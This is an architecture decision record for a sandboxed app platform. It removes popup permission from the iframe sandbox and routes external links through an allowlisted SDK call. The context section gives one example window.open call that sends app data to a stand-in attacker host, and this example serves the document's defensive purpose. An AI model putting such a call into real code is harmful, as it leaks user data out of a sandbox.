---
status: accepted
date: 2026-11-14
decision-makers: papaia Studio maintainers
consulted: threat model (A31)
---

# Remove `allow-popups` from the app sandbox; external links through the SDK

## Context and problem statement

The app iframe is sandboxed with `allow-scripts allow-forms allow-modals allow-popups`
([spec §3](../architecture/spec.md), ADR-0003). `connect-src 'none'`, `form-action 'none'` and the
shell's `frame-src` close network requests, form posts and in-frame navigation. `allow-popups`,
however, lets app code call `window.open("https://attacker.example/?d=<data>")` or render a
`target=_blank` link that a user clicks. The popup loads an external page whose URL carries data
the app obtained through the SDK. No CSP directive governs this navigation. This contradicts spec
principle 2 ("apps cannot perform network requests at all").

## Decision drivers

- No data path out of the iframe except through the gateway.
- Apps sometimes legitimately link to external resources (manuals, supplier portals).
- Behaviour must be consistent across Chromium, Firefox and WebKit.

## Considered options

1. Keep `allow-popups`; rely on static detection of `window.open` and external URLs
2. Remove `allow-popups`; add `studio.ui.openLink(url)` that the shell opens after checking a
   tenant allowlist, stripping query and fragment for non-allowlisted hosts, and showing an
   interstitial with the full target
3. Remove `allow-popups` and offer no external links

## Decision outcome

Chosen option: **2**, because it closes the channel while keeping a governed way to link out.
Static detection (option 1) cannot see URLs built at runtime.

Implemented (2026-11-14, together with [ADR-0025](0025-browser-exfiltration-defences.md)):

- spec §3: sandbox attribute becomes `allow-scripts allow-forms allow-modals`;
- SDK: `ui.openLink(url, { reason })`; links are an egress channel (`egress:link/<host>`) for
  hosts not on the allowlist, with class-based policy;
- console bridge: interstitial and allowlist;
- e2e sandbox tests: `window.open` and `target=_blank` must not open a window.

### Consequences

- Good, because the last browser-level exfiltration channel without user interaction beyond a click
  is closed.
- Bad, because existing app code using plain links must switch to the SDK call; the check pipeline
  can rewrite simple `<a href>` cases.
- Neutral, because `allow-modals` remains; `prompt()` dialogs are a phishing surface covered by the
  frame bar and review (residual risk R2).

### Confirmation

Cross-browser e2e test that popups are blocked; bridge unit tests for allowlist and query stripping.

### Implementation notes

- Sandbox everywhere (console runner, app-host CSP `sandbox`, `papaia-studio dev`, e2e harness):
  `allow-scripts allow-forms allow-modals`.
- `studio.ui.openLink(url, { reason })` resolves to `true` when the user opened the link. The
  bridge evaluates the tenant policy (`allowHosts` entries `host` or `*.host`, https only); hosts
  not listed are refused, or, with `allowUnlisted`, offered as bare origin only (query, path and
  fragment stripped). The console shows a confirmation dialog with host, full address and the
  app's reason (as an attributed quote), opens confirmed links with `noopener,noreferrer` and
  reports `link_opened` or `link_blocked` with the host only.
- The policy arrives with the launch answer (`AppLaunch.link_policy`); without it every external
  link is refused.
- The check pipeline blocks `window.open` (`js.window_open`) and warns on `target` other than
  `_self` and on `download` (`html.link_target`).
- Deferred: treating links as an information-flow sink with class-based policy (`egress:link/<host>`)
  and automatic rewriting of plain `<a href>` links by the pipeline.

## More information

Threat model A31 and §4.2; [data exfiltration](../security/data-exfiltration.md).
